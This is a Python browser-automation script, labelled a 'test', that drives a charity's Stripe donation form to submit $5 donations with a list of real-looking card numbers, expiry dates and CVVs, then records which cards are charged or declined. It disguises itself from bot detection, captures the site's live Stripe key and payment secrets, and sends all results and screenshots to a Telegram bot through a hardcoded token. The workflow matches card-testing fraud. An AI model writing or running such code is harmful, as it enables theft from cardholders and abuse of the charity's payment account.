#!/usr/bin/env python3
# ============================================================
#  khair_test.py — v3 — Khair-Relief 3-step form
#  Fixed: amount field, Stripe Payment Element, 3-step flow
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx

from playwright.async_api import async_playwright

KHAIR_URL = "https://khair-relief.org/donations/qurbans/"
SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "5331030162573089|08|2028|656",
    "5104040287872188|12|2027|951",
]

DONOR = {
    "first_name": "Brop",
    "last_name": "Wafa",
    "email": "wafabro6576@gmail.com",
    "amount": "5",
    "country": "US",
    "postal_code": "90011",
}

captured = {
    "pi_id": None,
    "client_secret": None,
    "pk_live": None,
    "confirm_responses": [],
    "create_requests": [],
    "confirm_requests": [],
}
confirm_responses = []


def log(msg):
    print(f"[KHAIR] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


async def main():
    await tg_send_text("🚀 Khair v3 starting")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                "--disable-gpu", "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                ),
                viewport={"width": 430, "height": 932},
                locale="en-US",
                timezone_id="America/New_York",
                is_mobile=True, has_touch=True, device_scale_factor=2,
            )
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
            """)
            page = await ctx.new_page()

            async def on_request(req):
                url = req.url
                method = req.method
                try:
                    if "api.stripe.com/v1/payment_intents" in url and method == "POST" and "/confirm" not in url:
                        pd = req.post_data or ""
                        captured["create_requests"].append(pd[:1500])
                        log(f"→ CREATE payment_intents")
                        await tg_send_text(f"→ CREATE pi\n{pd[:500]}")

                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url and method == "POST":
                        pd = req.post_data or ""
                        captured["confirm_requests"].append(pd[:1500])
                        m = re.search(r'client_secret=([^&]+)', pd)
                        if m:
                            captured["client_secret"] = m.group(1)
                        m2 = re.search(r'payment_intents/(pi_[a-zA-Z0-9]+)/confirm', url)
                        if m2:
                            captured["pi_id"] = m2.group(1)
                        log(f"→ CONFIRM pi={captured['pi_id']}")
                        await tg_send_text(f"→ CONFIRM pi={captured['pi_id']}")

                    m = re.search(r'pk_live_[A-Za-z0-9]+', url)
                    if m and not captured["pk_live"]:
                        captured["pk_live"] = m.group(0)
                        log(f"✓ pk_live: {captured['pk_live'][:50]}...")
                except Exception as e:
                    log(f"on_request err: {e}")

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" not in url:
                        txt = await resp.text()
                        try:
                            j = json.loads(txt)
                            if j.get("id", "").startswith("pi_"):
                                captured["pi_id"] = j["id"]
                                captured["client_secret"] = j.get("client_secret", "")
                                log(f"✓ CREATE: pi={j['id']} amount={j.get('amount')} {j.get('currency')}")
                                await tg_send_text(
                                    f"✓ CREATE pi\n"
                                    f"pi_id: {j['id']}\n"
                                    f"amount: {j.get('amount')} {j.get('currency')}\n"
                                    f"client_secret: {j.get('client_secret','')[:60]}...\n"
                                    f"description: {j.get('description')}"
                                )
                        except Exception:
                            pass

                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url:
                        txt = await resp.text()
                        confirm_responses.append({"status": resp.status, "body": txt[:2000]})
                        try:
                            j = json.loads(txt)
                            if "error" in j:
                                err = j["error"]
                                log(f"✓ CONFIRM ERROR: {err.get('code')} / {err.get('decline_code')} / {err.get('message')}")
                                await tg_send_text(
                                    f"✓ CONFIRM ERROR ({resp.status})\n"
                                    f"code: {err.get('code')}\n"
                                    f"decline: {err.get('decline_code')}\n"
                                    f"msg: {err.get('message')}\n"
                                    f"pi: {err.get('payment_intent', {}).get('id')}\n"
                                    f"status: {err.get('payment_intent', {}).get('status')}"
                                )
                            else:
                                log(f"✓ CONFIRM OK: status={j.get('status')} pi={j.get('id')}")
                                await tg_send_text(
                                    f"✓ CONFIRM OK ({resp.status})\n"
                                    f"pi: {j.get('id')}\n"
                                    f"status: {j.get('status')}\n"
                                    f"amount: {j.get('amount')} {j.get('currency')}"
                                )
                        except Exception:
                            await tg_send_text(f"✓ CONFIRM raw: {txt[:500]}")
                except Exception as e:
                    log(f"on_response err: {e}")

            page.on("request", on_request)
            page.on("response", on_response)

            # ═══════════════════ OPEN PAGE ═══════════════════
            log("opening page")
            await page.goto(KHAIR_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(8000)  # زيادة الانتظار للفورم
            await shot(page, "01_loaded", "01 — Page loaded")

            # ═══════════════════ FIND GIVEWP IFRAME ═══════════════════
            log("finding GiveWP iframe...")
            give_frame = None
            for _ in range(40):
                for f in page.frames:
                    if "givewp-route=donation-form-view" in (f.url or ""):
                        give_frame = f
                        break
                if give_frame:
                    break
                await page.wait_for_timeout(500)

            if not give_frame:
                log("❌ GiveWP iframe not found")
                await tg_send_text("❌ GiveWP iframe not found")
                await shot(page, "02_no_iframe", "02 — No iframe")
                return

            log(f"✓ GiveWP iframe: {give_frame.url[:100]}")
            await page.wait_for_timeout(4000)  # انتظر الفورم يـ load
            await shot(page, "03_iframe_loaded", "03 — GiveWP iframe loaded")

            # ═══════════════════ STEP 1 — AMOUNT ═══════════════════
            log("Step 1 — amount")
            # الصفحة فيها أزرار جاهزة ($186, $205, ...) + زر Custom
            # + input رقمي مخصص
            # اضغط زر Custom لو موجود
            custom_clicked = False
            for sel in [
                'button:has-text("Custom")',
                'label:has-text("Custom")',
                'input[placeholder*="custom" i]',
                'input[placeholder*="amount" i]',
                'input[type="number"]',
            ]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.scroll_into_view_if_needed()
                        await loc.click()
                        await give_frame.wait_for_timeout(500)
                        if sel.startswith("input"):
                            await loc.fill("")
                            await loc.type(DONOR["amount"], delay=50)
                        custom_clicked = True
                        log(f"✓ amount step: {sel}")
                        break
                except Exception:
                    continue

            if not custom_clicked:
                log("⚠ amount step — trying input#amount-custom")
                try:
                    inp = give_frame.locator('input#amount-custom').first
                    if await inp.count() > 0:
                        await inp.fill("")
                        await inp.type(DONOR["amount"], delay=50)
                        custom_clicked = True
                except Exception:
                    pass

            await give_frame.wait_for_timeout(1500)
            await shot(page, "04_amount", "04 — Amount filled")

            # اضغط Continue (step 1)
            log("Continue (step 1)")
            for sel in ['button:has-text("Continue")', 'button[type="submit"]',
                        'button:has-text("Next")']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=10000)
                        log(f"✓ clicked: {sel}")
                        break
                except Exception:
                    continue

            await page.wait_for_timeout(3000)
            await shot(page, "05_after_continue1", "05 — After Continue (step 1)")

            # ═══════════════════ STEP 2 — NAME + EMAIL ═══════════════════
            log("Step 2 — name + email")
            for sel, val in [
                ('input[name="firstName"]', DONOR["first_name"]),
                ('input[name="lastName"]', DONOR["last_name"]),
                ('input[name="email"]', DONOR["email"]),
            ]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await give_frame.wait_for_timeout(100)
                        await loc.fill("")
                        await loc.type(val, delay=30)
                        log(f"✓ {sel} = {val}")
                except Exception as e:
                    log(f"fill {sel} err: {e}")

            await page.wait_for_timeout(1500)
            await shot(page, "06_name", "06 — Name filled")

            # اضغط Continue (step 2)
            log("Continue (step 2)")
            for sel in ['button:has-text("Continue")', 'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=10000)
                        log(f"✓ clicked: {sel}")
                        break
                except Exception:
                    continue

            await page.wait_for_timeout(5000)  # Stripe Payment Element يحتاج وقت
            await shot(page, "07_after_continue2", "07 — After Continue (step 2)")

            # ═══════════════════ STEP 3 — PAYMENT ═══════════════════
            log("Step 3 — payment (Stripe Payment Element)")
            await page.wait_for_timeout(4000)
            await shot(page, "08_payment_step", "08 — Payment step")

            # ═══════════════════ FIND CARD INPUTS ═══════════════════
            log("looking for card input fields...")

            async def find_card_frame():
                """يبحث عن input[name="cardNumber"] في كل الـ frames."""
                for f in page.frames:
                    try:
                        if await f.locator('input[name="cardNumber"]').count() > 0:
                            return f, "input[name='cardNumber']"
                        if await f.locator('input[autocomplete="cc-number"]').count() > 0:
                            return f, "input[autocomplete='cc-number']"
                        if await f.locator('input[name="cardnumber"]').count() > 0:
                            return f, "input[name='cardnumber']"
                        if await f.locator('input[placeholder*="Card number" i]').count() > 0:
                            return f, "input[placeholder='Card number']"
                    except Exception:
                        continue
                return None, None

            # استنى الـ Stripe frame يظهر (60 ثانية max)
            stripe_frame = None
            stripe_sel = None
            for attempt in range(60):
                stripe_frame, stripe_sel = await find_card_frame()
                if stripe_frame:
                    log(f"✓ Stripe card input: {stripe_sel} in {stripe_frame.url[:80]}")
                    await tg_send_text(f"✓ Found card input: {stripe_sel} in frame: {stripe_frame.url[:80]}")
                    break
                if attempt == 30:
                    await shot(page, "09_waiting_stripe", "09 — Waiting for Stripe input")
                await page.wait_for_timeout(1000)

            if not stripe_frame:
                log("❌ Stripe card input not found after 60s")
                await tg_send_text("❌ Stripe card input not found after 60s")
                for f in page.frames:
                    await tg_send_text(f"frame: {f.url[:150]}")
                await shot(page, "09_no_stripe", "09 — No Stripe input")
                return

            await page.wait_for_timeout(2000)
            await shot(page, "09_stripe_found", "09 — Stripe card input found")

            # ═══════════════════ PROCESS CARDS ═══════════════════
            for card_idx, card_full in enumerate(TEST_CARDS):
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"\n=== CARD {card_idx+1}: {cc[:6]}****{cc[-4:]} ===")
                await tg_send_text(f"\n=== CARD {card_idx+1} ===\n{cc[:6]}****{cc[-4:]}")

                # refresh stripe frame ref
                stripe_frame, stripe_sel = await find_card_frame()
                if not stripe_frame:
                    log("❌ stripe_frame lost")
                    await tg_send_text("❌ stripe_frame lost")
                    break

                # type card in the stripe frame
                async def type_field_in_frame(frame, selectors, value):
                    for sel in selectors:
                        try:
                            loc = frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(200)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.wait_for_timeout(100)
                                await page.keyboard.type(value, delay=50)
                                await page.wait_for_timeout(200)
                                return True
                        except Exception:
                            continue
                    return False

                # card number
                ok1 = await type_field_in_frame(stripe_frame,
                    ['input[name="cardNumber"]', 'input[autocomplete="cc-number"]',
                     'input[name="cardnumber"]', 'input[placeholder*="Card number" i]'], cc)
                # expiry
                ok2 = await type_field_in_frame(stripe_frame,
                    ['input[name="cardExpiry"]', 'input[autocomplete="cc-exp"]',
                     'input[name="exp-date"]', 'input[placeholder*="MM" i]',
                     'input[placeholder*="MM / YY" i]'], f"{mm}/{yy}")
                # cvc
                ok3 = await type_field_in_frame(stripe_frame,
                    ['input[name="cardCvc"]', 'input[autocomplete="cc-csc"]',
                     'input[name="cvc"]', 'input[placeholder*="CVC" i]'], cvv)

                log(f"typed: num={ok1} exp={ok2} cvc={ok3}")
                await tg_send_text(f"typed: num={ok1} exp={ok2} cvc={ok3}")

                await page.wait_for_timeout(1500)
                await shot(page, f"10_card{card_idx+1}_typed", f"10 — Card {card_idx+1} typed")

                # click Donate Now
                log("clicking Donate Now...")
                clicked = False
                for sel in [
                    'button[type="submit"]:has-text("Donate now")',
                    'button:has-text("Donate now")',
                    'button[type="submit"]:has-text("Donate Now")',
                    'button:has-text("Donate Now")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000)
                            log(f"✓ clicked: {sel}")
                            await tg_send_text(f"→ clicked '{sel}'")
                            clicked = True
                            break
                    except Exception:
                        continue

                if not clicked:
                    log("❌ donate button not found")
                    await shot(page, f"11_card{card_idx+1}_no_btn", "11 — no button")
                    break

                log("waiting for confirm...")
                await tg_send_text("⏳ waiting for confirm...")
                before = len(confirm_responses)
                for _ in range(120):
                    await page.wait_for_timeout(500)
                    if len(confirm_responses) > before:
                        break

                await shot(page, f"12_card{card_idx+1}_after", f"12 — After card {card_idx+1}")

                cur_url = page.url or ""
                log(f"url: {cur_url[:150]}")
                if "givewp-receipt-id" in cur_url:
                    log("✓ CHARGE")
                    await tg_send_text(f"✓ CHARGE — {cur_url[:200]}")
                    break

                if len(confirm_responses) > before:
                    r = confirm_responses[-1]
                    log(f"confirm: {r['status']}")
                    await tg_send_text(f"confirm #{card_idx+1} ({r['status']}):\n{r['body'][:800]}")

                await page.wait_for_timeout(3000)

            # ═══════════════════ FINAL ═══════════════════
            summary = {
                "pi_id": captured["pi_id"],
                "client_secret": captured["client_secret"][:80] if captured["client_secret"] else None,
                "pk_live": captured["pk_live"][:80] if captured["pk_live"] else None,
                "confirm_count": len(confirm_responses),
                "create_count": len(captured["create_requests"]),
                "confirm_requests_count": len(captured["confirm_requests"]),
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")
            await tg_send_text("✅ Test complete")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
